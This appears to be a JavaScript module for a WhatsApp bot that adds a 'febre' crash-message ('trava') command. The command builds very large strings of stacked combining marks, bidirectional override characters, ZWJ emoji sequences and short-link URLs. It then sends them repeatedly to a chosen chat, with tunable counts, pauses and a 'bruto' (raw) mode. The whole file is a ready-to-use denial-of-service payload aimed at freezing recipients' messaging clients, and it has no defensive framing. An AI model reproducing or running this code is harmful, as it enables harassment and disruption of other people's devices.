import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, numero, limite, sleep } from "../../../utils/travaLib.js";

const MARCAS = [
  "\u0300","\u0301","\u0302","\u0303","\u0304","\u0305","\u0306","\u0307","\u0308","\u0309",
  "\u030a","\u030b","\u030c","\u030d","\u030e","\u030f","\u0310","\u0311","\u0312","\u0313",
  "\u0314","\u0315","\u0316","\u0317","\u0318","\u0319","\u031a","\u031b","\u031c","\u031d",
  "\u0320","\u0323","\u0324","\u0325","\u0326","\u0327","\u0328","\u0329","\u032a","\u032b",
];

const BIDI = ["\u202A", "\u202B", "\u202D", "\u202E", "\u2066", "\u2067", "\u2068", "\u2069"];
const RTL = ["ا", "ب", "ت", "ث", "ج", "ح", "ع", "غ", "ف", "ق"];
const ZWJ = "\u200D";
const VS = "\uFE0F";
const EMOJI = ["👨", "👩", "👧", "👦", "🧑", "👶", "🐺", "🦠"];

const URLS = ["wa.me", "bit.ly", "t.me", "youtu.be", "maps.app.goo.gl"];

const LIMITE_BYTES = 60000;

function montar(modo, orcamento) {
  const partes = [];
  let bytes = 0;
  let i = 0;

  const cabe = (s) => bytes + Buffer.byteLength(s, "utf8") <= orcamento;

  const marcas = () => {
    const base = "a";
    const qtd = 24;
    let s = base;
    for (let k = 0; k < qtd; k++) s += MARCAS[(i + k) % MARCAS.length];
    return s;
  };

  const bidi = () => {
    const c = BIDI[i % BIDI.length];
    const r = RTL[i % RTL.length];
    return `${c}${r}${c}a${c}1${c}`;
  };

  const zwj = () => {
    let s = "";
    for (let k = 0; k < 4; k++) {
      s += EMOJI[(i + k) % EMOJI.length] + VS + ZWJ;
    }
    return s;
  };

  const url = () => `https://${URLS[i % URLS.length]}/${(i * 7919).toString(36)} `;

  while (bytes < orcamento) {
    let pedaco;

    if (modo === "marcas") pedaco = marcas();
    else if (modo === "bidi") pedaco = bidi();
    else if (modo === "zwj") pedaco = zwj();
    else if (modo === "url") pedaco = url();
    else pedaco = marcas() + bidi() + zwj();

    if (!cabe(pedaco)) break;

    partes.push(pedaco);
    bytes += Buffer.byteLength(pedaco, "utf8");
    i++;
  }

  return partes.join("");
}

const mod = {
  slug: "febre",
  nome: "febre",
  async run(sock, jid, opts = {}) {
    const bruto = opts.bruto === "true";
    const modo = ["marcas", "bidi", "zwj", "url", "misto"].includes(opts.modo)
      ? opts.modo
      : "misto";

    const mensagens = limite(opts.n ?? opts.mensagens, 1, 60, bruto ? 24 : 8);
    const pausa = limite(opts.pausa, 30, 2000, bruto ? 40 : 150);
    const bytes = limite(opts.bytes, 1000, LIMITE_BYTES, bruto ? LIMITE_BYTES : 40000);

    const corpo = montar(modo, bytes);
    const medido = Buffer.byteLength(corpo, "utf8");

    for (let r = 0; r < mensagens; r++) {
      await sock.relayMessage(
        jid,
        {
          extendedTextMessage: {
            text: `🔥🦠 ${modo} ${r + 1}/${mensagens}\n${corpo}`,
          },
        },
        { messageId: novoId() }
      );

      if (r < mensagens - 1) await sleep(pausa);
    }

    return { mensagens, botoes: 0, bytes: medido * mensagens, mencoes: 0 };
  },
};

export default {
  name: "febre",
  description: "Texto hostil para o shaper: marcas, bidi, ZWJ e URLs numa linha só.",
  commands: ["febre", "trava-febre"],
  usage: `${PREFIX}trava febre --modo misto --n 8 --bruto`,
  handle: (ctx) => executarTrava(ctx, mod),
};